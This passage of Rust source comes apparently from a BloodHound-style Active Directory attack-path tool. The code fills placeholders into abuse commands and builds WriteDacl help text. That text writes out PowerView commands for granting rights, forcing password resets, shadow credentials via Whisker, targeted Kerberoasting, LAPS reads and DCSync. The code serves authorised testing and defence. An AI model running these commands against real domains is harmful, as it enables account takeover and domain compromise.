            &format!("-target '{}'", context.target_identity),
            &format!("-target '{target_account}'"),
        )
        .replace(
            &format!("-target \"{}\"", context.target_identity),
            &format!("-target \"{target_account}\""),
        )
        .replace(
            &format!("$ComputerName = {}", context.target_identity),
            &format!("$ComputerName = {target_computer}"),
        )
        .replace(
            &format!("-ComputerName {}", context.target_identity),
            &format!("-ComputerName {target_computer}"),
        )
        .replace(
            &format!("(samaccountname={})", context.target_identity),
            &format!("(samaccountname={target_account})"),
        )
        .replace("HOST/victim", &format!("HOST/{victim_host}"))
        .replace(
            "-domain-netbios $DOMAIN",
            &format!("-domain-netbios {domain_netbios}"),
        )
        .replace("$DomainController", dc_host)
        .replace("$DC_IP", dc_ip)
        .replace("$TargetComputer", target_computer)
        .replace("$USER", controlled)
        .replace("$PASSWORD", "<PASSWORD>")
        .replace("$DOMAIN", auth_domain);

    let (mut expanded, protected_values) = ui_protect_abuse_command_values(&command, context);

    let composite_replacements = [
        ("'domain'/'user':'password'", impacket_identity.as_str()),
        ("'DOMAIN'/'USER':'PASSWORD'", impacket_identity.as_str()),
        ("domain/user:password", slash_identity.as_str()),
        ("'domain/victim'", delegation_identity.as_str()),
        (
            "domain/attackersystem$:Summer2018!",
            attacker_machine_identity.as_str(),
        ),
        ("ATTACKER@CORP.LOCAL", source_upn.as_str()),
        ("john@corp.local", source_upn.as_str()),
        ("user@corp.local", source_upn.as_str()),
        ("USER@CORP.LOCAL", source_upn.as_str()),
        ("VICTIM@CORP.LOCAL", victim_upn.as_str()),
        ("victim@corp.local", victim_upn.as_str()),
        ("administrator@corp.local", impersonated_upn.as_str()),
        ("contoso\\administrator", impersonated_identity.as_str()),
        ("DOMAIN\\Administrator", domain_admin_identity.as_str()),
        ("PRINCIPAL@DOMAIN.NAME", source_upn.as_str()),
        ("CERTTEMPLATE@DOMAIN.NAME", template_identity.as_str()),
        ("VICTIM$", victim_computer_account.as_str()),
        ("TARGET.CORP.LOCAL", target_host),
        ("target.corp.local", target_host),
        ("VICTIM.CORP.LOCAL", victim_host),
        ("victim.corp.local", victim_host),
        ("TARGETCOMPUTER.testlab.local", target_host),
        ("targetcomputer.testlab.local", target_host),
        ("PRIMARY.testlab.local", target_computer),
        ("targetdc.domain.local", dc_host),
        (
            "uncondel.domain.local",
            context
                .source_host
                .as_deref()
                .unwrap_or("<SOURCE_COMPUTER>"),
        ),
        ("compromiseddc.otherdomain.local", source_dc_host),
        ("ca01.corp.local\\CORP-CA01-CA", "<CA_SERVER>\\<CA_NAME>"),
        (
            "rootdomaindc.forestroot.com\\forestroot-RootDomainDC-CA",
            "<CA_SERVER>\\<CA_NAME>",
        ),
        ("administrator.pfx", "<IMPERSONATED_USER>.pfx"),
        ("user.pfx", "<CONTROLLED_USER>.pfx"),
        ("TARGET.pfx", target_pfx),
        ("172.16.126.128", dc_ip),
        ("10.4.0.4", dc_ip),
        ("TESTLAB\\dfm.a", "<DOMAIN_NETBIOS>\\<CONTROLLED_USER>"),
        ("DUMPSTER\\tim", "<DOMAIN_NETBIOS>\\<CONTROLLED_USER>"),
        ("BASTION\\bldc01", target_dc_identity.as_str()),
        ("dc01.dumpster.fire", source_dc_host),
        ("CN=USERS,DC=DUMPSTER,DC=FIRE", target_dn),
        ("nonexistent/BLAHBLAH", "<TEMPORARY_SPN>"),
        ("EF266C6B963C0BB683941032008AD47F", "<NT_HASH>"),
        ("2b576acbe6bcfda7294d6bd18041b8fe", "<NT_HASH>"),
        (
            "S-1-5-21-976219687-1556195986-4104514715-500",
            impersonated_sid,
        ),
        (
            "S-1-5-21-976219687-1556195986-4104514715-12345",
            context
                .source_sid
                .as_deref()
                .unwrap_or("<CONTROLLED_USER_SID>"),
        ),
    ];
    for (placeholder, value) in composite_replacements {
        expanded = expanded.replace(placeholder, value);
    }
    expanded = expanded.replace("DOMAIN/", &format!("{auth_domain}/"));
    if command.to_ascii_lowercase().contains("certipy") {
        expanded = ui_replace_command_token(&expanded, "SERVER", ca_host);
    }
    let group_membership_command = expanded.contains("group addmem")
        || expanded.contains("Add-DomainGroupMember")
        || expanded.contains("Get-DomainGroupMember");
    if group_membership_command {
        expanded = expanded
            .replace("TargetGroup", target_group)
            .replace("TargetUser", membership_user)
            .replace("Domain Admins", target_group)
            .replace("harmj0y", membership_user);
    }
    expanded = expanded
        .replace(
            "-OwnerIdentity harmj0y",
            &format!("-OwnerIdentity {owner_principal}"),
        )
        .replace(
            "-TargetIdentity harmj0y",
            &format!("-TargetIdentity {target_object}"),
        )
        .replace("-Identity harmj0y", &format!("-Identity {target_object}"))
        .replace(
            "Get-DomainSPNTicket -Credential $Cred harmj0y",
            &format!("Get-DomainSPNTicket -Credential $Cred {target_user}"),
        )
        .replace("/user:harmj0y", "/user:<DCSYNC_USER>");
    expanded = expanded
        .replace("<CA_SERVER>\\<CA_NAME>", &format!("{ca_host}\\{ca_name}"))
        .replace(
            "<DOMAIN_NETBIOS>\\<CONTROLLED_USER>",
            &format!(
                "{}\\{controlled}",
                context
                    .domain_netbios
                    .as_deref()
                    .unwrap_or("<DOMAIN_NETBIOS>")
            ),
        )
        .replace(
            "/impersonateuser:admin",
            "/impersonateuser:<IMPERSONATED_USER>",
        )
        .replace("-impersonate 'admin'", "-impersonate '<IMPERSONATED_USER>'")
        .replace("--upn Administrator", "--upn <IMPERSONATED_USER>")
        .replace(
            "--upn administrator@corp.local",
            "--upn <IMPERSONATED_USER>@<DOMAIN>",
        )
        .replace(
            "<DOMAIN/targetuser>",
            &format!("{destination_domain}/{target_user}"),
        )
        .replace("<TargetPrincipal>", target_object)
        .replace("<target DC DNS name>", dc_host)
        .replace("<target DC IP>", dc_ip)
        .replace(
            "<target domain DNS name>",
            context.target_domain.as_deref().unwrap_or(auth_domain),
        )
        .replace(
            "<target SID>",
            context.target_sid.as_deref().unwrap_or("<TARGET_SID>"),
        )
        .replace(
            "<computer ip>",
            context.target_ip.as_deref().unwrap_or("<TARGET_IP>"),
        )
        .replace(
            "<compromised computer IP>",
            context
                .source_ip
                .as_deref()
                .unwrap_or("<COMPROMISED_COMPUTER_IP>"),
        )
        .replace(
            "<compromised DC IP>",
            context
                .source_dc_ip
                .as_deref()
                .or(context.source_ip.as_deref())
                .unwrap_or("<COMPROMISED_DC_IP>"),
        )
        .replace("<domain>", auth_domain)
        .replace("<username>", controlled)
        .replace("<password>", "<PASSWORD>")
        .replace("<ntlm hash>", "<NT_HASH>")
        .replace("<krbtgt NT hash>", "<KRBTGT_NT_HASH>")
        .replace("<krbtgt AES256 secret key>", "<KRBTGT_AES256_KEY>")
        .replace("<RC4 trust key>", "<TRUST_RC4_KEY>")
        .replace("<cert base64>", "<CERTIFICATE_BASE64>");

    let known_tokens = [
        ("ATTACKER-DN", source_dn),
        ("VICTIM-DN", victim_dn),
        ("TEMPLATE-DN", template_dn),
        ("groupDistinguishedName", target_dn),
        ("DomainDisinguishedName", domain_dn),
        ("DomainDistinguishedName", domain_dn),
        ("OUDistinguishedName", target_dn),
        ("containerDistinguishedName", target_dn),
        ("template-dn", template_dn),
        (
            "DOMAIN-DNS-NAME",
            context.target_domain.as_deref().unwrap_or(auth_domain),
        ),
        ("domain.local", auth_domain),
        (
            "bastion.local",
            context.target_domain.as_deref().unwrap_or(auth_domain),
        ),
        ("dumpster.fire", destination_domain),
        ("forestroot.com", destination_domain),
        ("CORP.LOCAL", destination_domain),
        ("corp.local", destination_domain),
        ("testlab.local", destination_domain),
        ("DOMAIN.NAME", destination_domain),
        ("controlledUser", controlled),
        ("ControlledUser", controlled),
        ("controlledAccount", controlled),
        ("ControlledAccount", controlled),
        ("attacker", controlled),
        ("dfm", controlled),
        ("itadmin", controlled),
        ("principal", controlled),
        ("JKHOLER", controlled),
        ("JKOHLER", controlled),
        ("harmj0y", target_object),
        ("john", controlled),
        ("ATTACKER", controlled),
        ("USER", controlled),
        ("TargetGroup", target_group),
        ("Domain Admins", target_group),
        ("TargetUser", target_user),
        ("targetUser", target_user),
        ("targetAccount", target_object),
        ("TargetPrincipal", target_object),
        ("TargetComputer", target_computer),
        ("windows1", target_object),
        ("MachineName", target_computer),
        ("andy", target_object),
        ("User", template_name),
        ("user", controlled),
        ("ca_host", ca_host),
        ("ca_name", ca_name),
        ("vulnerable template", template_name),
        ("WIN10", target_computer),
        (
            "VICTIM_IP",
            if is_external_victim {
                "<VICTIM_IP>"
            } else {
                context.target_ip.as_deref().unwrap_or("<TARGET_IP>")
            },
        ),
        (
            "TARGET_IP",
            context.target_ip.as_deref().unwrap_or("<TARGET_IP>"),
        ),
        ("VICTIM", victim_account),
        ("victim", victim_account),
        ("TestGPO", target_object),
        ("MyGPO", target_object),
        ("DomainController", dc_host),
        ("DOMAINCONTROLLER", dc_host),
        ("DOMAIN_CONTROLLER", dc_host),
        ("DC_IP", dc_ip),
        ("IP", dc_ip),
        ("domain", auth_domain),
        ("CA-SERVER", ca_host),
        ("ca.corp.local", ca_host),
        ("CA-NAME", ca_name),
        ("CORP-CA01-CA", ca_name),
        ("corp-DC-CA", ca_name),
        ("RootDomainDC-CA", ca_name),
        ("TEMPLATE", template_name),
        ("TemplateCN", template_name),
        ("TemplateName", template_name),
        ("CustomUser", template_name),
        ("MyTemplate", template_name),
        (
            "DOMAIN",
            if is_external_victim && command.contains("/domain:DOMAIN") {
                destination_domain
            } else {
                auth_domain
            },
        ),
    ];
    for (placeholder, value) in known_tokens {
        expanded = ui_replace_command_token(&expanded, placeholder, value);
    }

    let explicit_placeholders = [
        ("newP@ssword2022", "<NEW_PASSWORD>"),
        ("Password123!", "<PASSWORD>"),
        ("Password123", "<PASSWORD>"),
        ("Summer2018!", "<PASSWORD>"),
        ("Summer2018", "<PASSWORD>"),
        ("somepassword", "<PASSWORD>"),
        ("ItsPassword", "<PASSWORD>"),
        ("Passw0rd", "<PASSWORD>"),
        ("PASSWORD", "<PASSWORD>"),
        ("Password", "<PASSWORD>"),
        ("password", "<PASSWORD>"),
        ("PWD", "<PASSWORD>"),
        ("LMhash", "<LM_HASH>"),
        ("NThash", "<NT_HASH>"),
        ("ATTACKERSYSTEM$", "<ATTACKER_MACHINE>$"),
        ("ATTACKERSYSTEM", "<ATTACKER_MACHINE>"),
        ("attackersystem$", "<ATTACKER_MACHINE>$"),
        ("attackersystem", "<ATTACKER_MACHINE>"),
        ("BLAHBLAH", "<TEMPORARY_SPN>"),
        ("Administrator", "<IMPERSONATED_USER>"),
        ("forestrootda", "<IMPERSONATED_USER>"),
        ("TARGET$", "<TARGET_COMPUTER_ACCOUNT>"),
        ("TARGET", "<IMPERSONATED_USER>"),
        ("Target", "<NEW_IDENTITY>"),
        ("SPN", "<TEMPORARY_SPN>"),
        ("MyTask", "<TASK_NAME>"),
        ("ATTACKER_NETBIOS", "<ATTACKER_NETBIOS>"),
        ("SERVER_NETBIOS", "<SERVER_NETBIOS>"),
    ];
    for (placeholder, value) in explicit_placeholders {
        expanded = ui_replace_command_token(&expanded, placeholder, value);
    }

    for (sentinel, value) in protected_values {
        expanded = expanded.replace(&sentinel, &value);
    }
    let expanded = expanded
        .replace("{{source}}", &context.source_identity)
        .replace("{{target}}", &context.target_identity)
        .replace(
            "{{target_id}}",
            context
                .target_id
                .as_deref()
                .unwrap_or(&context.target_identity),
        )
        .replace("net rpc <PASSWORD>", "net rpc password")
        .replace("pth-net rpc <PASSWORD>", "pth-net rpc password");
    ui_normalize_abuse_placeholders(&expanded)
}

fn ui_normalize_abuse_placeholders(value: &str) -> String {
    let mut normalized = String::with_capacity(value.len());
    let mut remaining = value;
    while let Some(start) = remaining.find('<') {
        normalized.push_str(&remaining[..start]);
        let after_start = &remaining[start + 1..];
        let Some(end) = after_start.find('>') else {
            normalized.push_str(&remaining[start..]);
            return normalized;
        };
        let placeholder = &after_start[..end];
        if placeholder.is_empty() || placeholder.contains('<') {
            normalized.push('<');
            normalized.push_str(&after_start[..=end]);
        } else {
            normalized.push_str(&placeholder.to_ascii_uppercase());
        }
        remaining = &after_start[end + 1..];
    }
    normalized.push_str(remaining);
    normalized
}

fn ui_protect_abuse_command_values(
    command: &str,
    context: &UiAbuseCommandContext,
) -> (String, Vec<(String, String)>) {
    let mut values = vec![
        context.source_identity.as_str(),
        context.target_identity.as_str(),
    ];
    values.extend(
        [
            context.source_account.as_deref(),
            context.target_account.as_deref(),
            context.source_domain.as_deref(),
            context.target_domain.as_deref(),
            context.domain_netbios.as_deref(),
            context.source_dn.as_deref(),
            context.target_dn.as_deref(),
            context.domain_dn.as_deref(),
            context.source_sid.as_deref(),
            context.target_sid.as_deref(),
            context.target_id.as_deref(),
            context.source_host.as_deref(),
            context.source_ip.as_deref(),
            context.source_dc_host.as_deref(),
            context.source_dc_ip.as_deref(),
            context.target_host.as_deref(),
            context.target_ip.as_deref(),
            context.dc_host.as_deref(),
            context.dc_ip.as_deref(),
            context.ca_name.as_deref(),
            context.ca_host.as_deref(),
            context.template_name.as_deref(),
            context.template_dn.as_deref(),
        ]
        .into_iter()
        .flatten(),
    );
    values.sort_unstable();
    values.dedup();
    values.sort_unstable_by_key(|value| std::cmp::Reverse(value.len()));

    let mut protected_command = command.to_owned();
    let mut protected_values = Vec::new();
    for value in values {
        if value.len() < 3 || value.starts_with('<') || !protected_command.contains(value) {
            continue;
        }
        let sentinel = format!("\u{1f}ABH_VALUE_{}\u{1f}", protected_values.len());
        protected_command = protected_command.replace(value, &sentinel);
        protected_values.push((sentinel, value.to_owned()));
    }
    (protected_command, protected_values)
}

fn ui_replace_command_token(input: &str, token: &str, replacement: &str) -> String {
    let mut output = String::with_capacity(input.len());
    let mut cursor = 0;
    while let Some(relative) = input[cursor..].find(token) {
        let start = cursor + relative;
        let end = start + token.len();
        let before = input[..start].chars().next_back();
        let after = input[end..].chars().next();
        let boundary = |value: Option<char>| {
            value.is_none_or(|character| {
                !character.is_ascii_alphanumeric()
                    && !matches!(character, '_' | '.' | '-' | '\\' | '$')
            })
        };
        let explicit_placeholder = before == Some('<') && after == Some('>');
        let command_option = before == Some('/') && after == Some(':');
        if !explicit_placeholder && !command_option && boundary(before) && boundary(after) {
            output.push_str(&input[cursor..start]);
            output.push_str(replacement);
            cursor = end;
        } else {
            output.push_str(&input[cursor..end]);
            cursor = end;
        }
    }
    output.push_str(&input[cursor..]);
    output
}

fn ui_abuse_account_name(graph: &Graph, id: NodeId, authenticating: bool) -> Option<String> {
    let node = graph.node(id)?;
    if authenticating && !matches!(node.kind, NodeKind::User | NodeKind::Computer) {
        return None;
    }
    if let Some(value) = blood_string_prop(graph, id, &["samaccountname", "sam_account_name"]) {
        if !value.trim().is_empty() {
            return Some(value.trim().to_owned());
        }
    }
    let name = graph.node_name(id).trim();
    if let Some((account, _)) = name.split_once('@') {
        return (!account.is_empty()).then(|| account.to_owned());
    }
    if node.kind == NodeKind::Computer {
        let host = name.split('.').next().unwrap_or(name).trim_end_matches('$');
        return (!host.is_empty()).then(|| format!("{host}$"));
    }
    (!name.is_empty()).then(|| name.to_owned())
}

fn ui_abuse_short_name(graph: &Graph, id: NodeId) -> String {
    ui_abuse_account_name(graph, id, false).unwrap_or_else(|| graph.node_name(id).to_owned())
}

fn ui_abuse_node_dn(graph: &Graph, id: NodeId) -> Option<String> {
    graph
        .node(id)
        .and_then(|node| node.distinguished_name)
        .map(|value| graph.str(value).to_owned())
        .or_else(|| {
            blood_string_prop(
                graph,
                id,
                &["distinguishedname", "distinguished_name", "dn"],
            )
        })
}

fn ui_abuse_node_sid(graph: &Graph, id: NodeId) -> Option<String> {
    graph
        .node(id)
        .and_then(|node| node.sid.or(node.object_id))
        .map(|value| graph.str(value).to_owned())
}

fn ui_abuse_node_host(graph: &Graph, id: NodeId) -> Option<String> {
    blood_string_prop(
        graph,
        id,
        &["dnshostname", "dns_name", "hostname", "computername"],
    )
    .or_else(|| {
        graph.node(id).and_then(|node| {
            matches!(node.kind, NodeKind::Computer | NodeKind::EnterpriseCA).then(|| {
                graph
                    .node_name(id)
                    .split('@')
                    .next()
                    .unwrap_or_else(|| graph.node_name(id))
                    .trim_end_matches('$')
                    .to_owned()
            })
        })
    })
}

fn ui_abuse_node_ip(graph: &Graph, id: NodeId) -> Option<String> {
    blood_string_prop(
        graph,
        id,
        &["ip", "ipaddress", "ip_address", "ipv4", "ipv4address"],
    )
}

fn ui_abuse_node_domain(graph: &Graph, id: NodeId) -> Option<String> {
    if let Some(value) = blood_string_prop(graph, id, &["domain", "domainfqdn"]) {
        let value = value.trim();
        if !value.is_empty() {
            return Some(value.to_ascii_uppercase());
        }
    }
    if let Some(value) = ui_node_domain(graph, id) {
        return Some(value);
    }
    let node = graph.node(id)?;
    let name = graph.node_name(id).trim().trim_end_matches('$');
    if node.kind == NodeKind::Domain && name.contains('.') {
        return Some(name.to_ascii_uppercase());
    }
    if matches!(node.kind, NodeKind::Computer | NodeKind::EnterpriseCA) {
        if let Some((_, domain)) = name.split_once('.') {
            if !domain.is_empty() {
                return Some(domain.to_ascii_uppercase());
            }
        }
    }
    None
}

fn ui_unique_abuse_node<F>(
    graph: &Graph,
    kind: NodeKind,
    domain: Option<&str>,
    predicate: F,
) -> Option<NodeId>
where
    F: Fn(&abh_schema::NodeRecord) -> bool,
{
    let candidates = graph
        .nodes
        .iter()
        .filter(|node| node.kind == kind && predicate(node))
        .filter(|node| {
            domain.is_none_or(|expected| {
                ui_abuse_node_domain(graph, node.id)
                    .is_some_and(|actual| actual.eq_ignore_ascii_case(expected))
            })
        })
        .map(|node| node.id)
        .collect::<Vec<_>>();
    (candidates.len() == 1).then(|| candidates[0])
}

fn ui_abuse_related_node(
    graph: &Graph,
    edge: &abh_schema::EdgeRecord,
    kind: NodeKind,
    domain: Option<&str>,
) -> Option<NodeId> {
    for endpoint in [edge.src, edge.dst] {
        if graph.node(endpoint).is_some_and(|node| node.kind == kind) {
            return Some(endpoint);
        }
    }
    let mut candidates = BTreeSet::new();
    for endpoint in [edge.src, edge.dst] {
        for adjacent in graph
            .outgoing_edges(endpoint)
            .map(|candidate| candidate.dst)
            .chain(
                graph
                    .incoming_edges(endpoint)
                    .map(|candidate| candidate.src),
            )
        {
            if graph.node(adjacent).is_some_and(|node| node.kind == kind)
                && domain.is_none_or(|expected| {
                    ui_abuse_node_domain(graph, adjacent)
                        .is_some_and(|actual| actual.eq_ignore_ascii_case(expected))
                })
            {
                candidates.insert(adjacent);
            }
        }
    }
    (candidates.len() == 1).then(|| *candidates.first().expect("one candidate"))
}

fn ui_generated_relationship_help_lines(
    graph: &Graph,
    edge: &abh_schema::EdgeRecord,
    relationship: &str,
    tab: UiRelationshipHelpTab,
    width: usize,
) -> Vec<String> {
    let target = graph.node(edge.dst);
    let target_type = target.map(|node| node.kind.as_str()).unwrap_or("Unknown");
    let has_laps = target.is_some_and(|node| node.flags.contains(NodeFlags::LAPS));
    let variant = GENERATED_HELP_VARIANTS
        .iter()
        .filter(|variant| variant.relationship.eq_ignore_ascii_case(relationship))
        .filter(|variant| variant.tab == tab.key())
        .filter(|variant| variant.has_laps.is_none_or(|required| required == has_laps))
        .filter_map(|variant| {
            let target_score = match variant.target_type {
                Some(value) if value.eq_ignore_ascii_case(target_type) => 4,
                Some("*") => 2,
                None => 1,
                _ => return None,
            };
            let laps_score = usize::from(variant.has_laps.is_some());
            Some((target_score + laps_score, variant))
        })
        .max_by_key(|(score, _)| *score)
        .map(|(_, variant)| variant);
    let Some(variant) = variant else {
        return vec!["No abuse information available for this node type.".to_owned()];
    };

    let mut lines = Vec::new();
    for line in variant.lines {
        let text = ui_expand_generated_help_text(graph, edge, line.text);
        match line.kind {
            GeneratedHelpLineKind::Heading => ui_push_right_section(&mut lines, &text),
            GeneratedHelpLineKind::Text => ui_push_right_paragraph(&mut lines, text, width),
            GeneratedHelpLineKind::Code => ui_push_right_code(&mut lines, &text, width),
            GeneratedHelpLineKind::Reference => lines.push(text),
        }
    }
    lines
}

fn ui_expand_generated_help_text(
    graph: &Graph,
    edge: &abh_schema::EdgeRecord,
    template: &str,
) -> String {
    let source_name = graph.node_name(edge.src);
    let target_name = graph.node_name(edge.dst);
    let source_kind = graph
        .node(edge.src)
        .map(|node| node.kind)
        .unwrap_or(NodeKind::Unknown);
    let target_kind = graph
        .node(edge.dst)
        .map(|node| node.kind)
        .unwrap_or(NodeKind::Unknown);
    let target_id = graph
        .node(edge.dst)
        .and_then(|node| node.object_id)
        .map(|id| graph.str(id))
        .unwrap_or(target_name);
    let source_subject = if source_kind == NodeKind::Group {
        format!(
            "The members of the {} {source_name} have",
            ui_write_dacl_type_name(source_kind)
        )
    } else {
        format!(
            "The {} {source_name} has",
            ui_write_dacl_type_name(source_kind)
        )
    };
    let source_actor = match source_kind {
        NodeKind::User => format!("{source_name} if you are not running a process as that user"),
        NodeKind::Computer => {
            format!("{source_name} if you are not running a process as that computer")
        }
        _ => format!("a member of {source_name} if you are not running a process as a member"),
    };

    template
        .replace("{{source_subject}}", &source_subject)
        .replace("{{source_actor}}", &source_actor)
        .replace("{{source_type}}", source_kind.as_str())
        .replace("{{target_type_name}}", ui_write_dacl_type_name(target_kind))
        .replace("{{target_type}}", target_kind.as_str())
        .replace("{{target_id}}", target_id)
        .replace("{{source}}", source_name)
        .replace("{{target}}", target_name)
}

// Help content adapted from SpecterOps BloodHound's WriteDacl components at
// commit 92f888bc1cc8e1c8d3a97fc9e4f2aac5ca1d8698 (Apache-2.0).
fn ui_write_dacl_general_lines(
    graph: &Graph,
    edge: &abh_schema::EdgeRecord,
    width: usize,
) -> Vec<String> {
    let source_name = graph.node_name(edge.src);
    let target_name = graph.node_name(edge.dst);
    let source_kind = graph
        .node(edge.src)
        .map(|node| node.kind)
        .unwrap_or(NodeKind::Unknown);
    let target_kind = graph
        .node(edge.dst)
        .map(|node| node.kind)
        .unwrap_or(NodeKind::Unknown);
    let actor = if source_kind == NodeKind::Group {
        format!(
            "The members of the {} {source_name} have",
            ui_write_dacl_type_name(source_kind)
        )
    } else {
        format!(
            "The {} {source_name} has",
            ui_write_dacl_type_name(source_kind)
        )
    };
    let mut lines = Vec::new();
    ui_push_right_paragraph(
        &mut lines,
        format!(
            "{actor} permissions to modify the DACL (Discretionary Access Control List) on the {} {target_name}.",
            ui_write_dacl_type_name(target_kind)
        ),
        width,
    );
    ui_push_right_paragraph(
        &mut lines,
        "With write access to the target object's DACL, you can grant yourself any permission you want on the object.",
        width,
    );
    lines
}

fn ui_write_dacl_type_name(kind: NodeKind) -> &'static str {
    match kind {
        NodeKind::GPO => "GPO",
        NodeKind::OU => "OU",
        NodeKind::CertTemplate => "certificate template",
        NodeKind::EnterpriseCA => "enterprise CA",
        NodeKind::RootCA => "root CA",
        NodeKind::NTAuthStore => "NTAuth store",
        NodeKind::AIACA => "AIA CA",
        NodeKind::User => "user",
        NodeKind::Group => "group",
        NodeKind::Computer => "computer",
        NodeKind::Domain => "domain",
        NodeKind::Container => "container",
        NodeKind::AzureUser => "azure user",
        NodeKind::AzureGroup => "azure group",
        NodeKind::AzureApp => "azure app",
        NodeKind::AzureServicePrincipal => "azure service principal",
        NodeKind::AzureRole => "azure role",
        NodeKind::AzureTenant => "azure tenant",
        NodeKind::Unknown => "object",
    }
}

fn ui_write_dacl_windows_abuse_lines(
    graph: &Graph,
    edge: &abh_schema::EdgeRecord,
    width: usize,
) -> Vec<String> {
    let source_name = graph.node_name(edge.src);
    let target_name = graph.node_name(edge.dst);
    let source_kind = graph
        .node(edge.src)
        .map(|node| node.kind)
        .unwrap_or(NodeKind::Unknown);
    let target = graph.node(edge.dst);
    let target_kind = target.map(|node| node.kind).unwrap_or(NodeKind::Unknown);
    let target_identity = ui_powershell_single_quote(target_name);
    let mut lines = Vec::new();

    match target_kind {
        NodeKind::Group => {
            ui_push_right_paragraph(
                &mut lines,
                "To abuse WriteDacl to a group object, you may grant yourself the AddMember permission. This can be accomplished using the Add-DomainObjectAcl function in PowerView.",
                width,
            );
            ui_push_write_dacl_credentials(&mut lines, source_name, source_kind, width);
            ui_push_right_paragraph(
                &mut lines,
                format!("Then, use Add-DomainObjectAcl, optionally specifying $Cred if you are not already running a process as {source_name}:"),
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Add-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights WriteMembers"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "You can now add members to the group using the net binary or PowerView's Add-DomainGroupMember.",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Add-DomainGroupMember -Identity '{target_identity}' -Members 'harmj0y' -Credential $Cred"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Finally, verify that the user was successfully added to the group with PowerView's Get-DomainGroupMember:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Get-DomainGroupMember -Identity '{target_identity}'"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Cleanup for this can be done using Remove-DomainObjectAcl:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Remove-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights WriteMembers"),
                width,
            );
        }
        NodeKind::User => {
            ui_push_right_paragraph(
                &mut lines,
                "To abuse WriteDacl to a user object, you may grant yourself the GenericAll permission. This can be accomplished using the Add-DomainObjectAcl function in PowerView.",
                width,
            );
            ui_push_write_dacl_credentials(&mut lines, source_name, source_kind, width);
            ui_push_right_paragraph(
                &mut lines,
                format!("Then, use Add-DomainObjectAcl, optionally specifying $Cred if you are not already running a process as {source_name}:"),
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Add-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights All"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                format!("The GenericAll permission grants {source_name} the ability to change the password of the user {target_name} without knowing their current password. This is equivalent to the \"ForceChangePassword\" edge in BloodHound."),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                format!("GenericAll also grants {source_name} the permission to write to the \"msds-KeyCredentialLink\" attribute of {target_name}. Writing to this property allows an attacker to create \"Shadow Credentials\" on the object and authenticate as the principal using kerberos PKINIT. This is equivalent to the \"AddKeyCredentialLink\" edge."),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                format!("Alternatively, GenericAll enables {source_name} to set a ServicePrincipalName (SPN) on the targeted user, which may be abused in a Targeted Kerberoast attack."),
                width,
            );

            ui_push_right_section(&mut lines, "Force Change Password attack");
            ui_push_right_paragraph(
                &mut lines,
                "Use PowerView's Set-DomainUserPassword. It supports alternate credentials and avoids spawning net.exe.",
                width,
            );
            ui_push_right_code(
                &mut lines,
                "$UserPassword = ConvertTo-SecureString 'Password123!' -AsPlainText -Force",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Set-DomainUserPassword -Identity '{target_identity}' -AccountPassword $UserPassword -Credential $Cred"),
                width,
            );

            ui_push_right_section(&mut lines, "Shadow Credentials attack");
            ui_push_right_paragraph(
                &mut lines,
                "To abuse the permission, use Whisker:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Whisker.exe add /target:\"{target_name}\""),
                width,
            );

            ui_push_right_section(&mut lines, "Targeted Kerberoast attack");
            ui_push_right_paragraph(
                &mut lines,
                "A targeted kerberoast attack can be performed using PowerView's Set-DomainObject along with Get-DomainSPNTicket.",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Set-DomainObject -Credential $Cred -Identity '{target_identity}' -SET @{{serviceprincipalname='nonexistent/BLAHBLAH'}}"),
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Get-DomainSPNTicket -Credential $Cred '{target_identity}' | fl"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "The recovered hash can be cracked offline. Clear the ServicePrincipalName after the attack:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Set-DomainObject -Credential $Cred -Identity '{target_identity}' -Clear serviceprincipalname"),
                width,
            );
        }
        NodeKind::Computer => {
            ui_push_right_paragraph(
                &mut lines,
                "To abuse WriteDacl to a computer object, you may grant yourself the GenericAll permission.",
                width,
            );
            ui_push_write_dacl_credentials(&mut lines, source_name, source_kind, width);
            ui_push_right_code(
                &mut lines,
                &format!("Add-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights All"),
                width,
            );
            if target.is_some_and(|node| node.flags.contains(NodeFlags::LAPS)) {
                ui_push_right_paragraph(
                    &mut lines,
                    format!("The GenericAll permission grants {source_name} the ability to obtain the LAPS (RID 500 administrator) password of {target_name}."),
                    width,
                );
                ui_push_right_section(&mut lines, "Retrieve LAPS Password");
                ui_push_right_paragraph(
                    &mut lines,
                    "Relevant legacy LAPS properties are ms-Mcs-AdmPwd and ms-Mcs-AdmPwdExpirationTime. Windows LAPS properties include msLAPS-Password, msLAPS-PasswordExpirationTime, and the encrypted password attributes.",
                    width,
                );
            }
            ui_push_right_paragraph(
                &mut lines,
                format!("GenericAll also grants {source_name} the permission to write to the \"msds-KeyCredentialLink\" attribute of {target_name}. Writing to this property allows an attacker to create \"Shadow Credentials\" on the object and authenticate as the principal using kerberos PKINIT. This is equivalent to the \"AddKeyCredentialLink\" edge."),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Alternatively, GenericAll on a computer object can be used to perform a Resource-Based Constrained Delegation attack.",
                width,
            );
            ui_push_right_section(&mut lines, "Shadow Credentials attack");
            ui_push_right_code(
                &mut lines,
                &format!("Whisker.exe add /target:\"{target_name}\""),
                width,
            );
        }
        NodeKind::Domain => {
            ui_push_right_paragraph(
                &mut lines,
                "To abuse WriteDacl to a domain object, you may grant yourself DCSync permissions.",
                width,
            );
            ui_push_write_dacl_credentials(&mut lines, source_name, source_kind, width);
            ui_push_right_code(
                &mut lines,
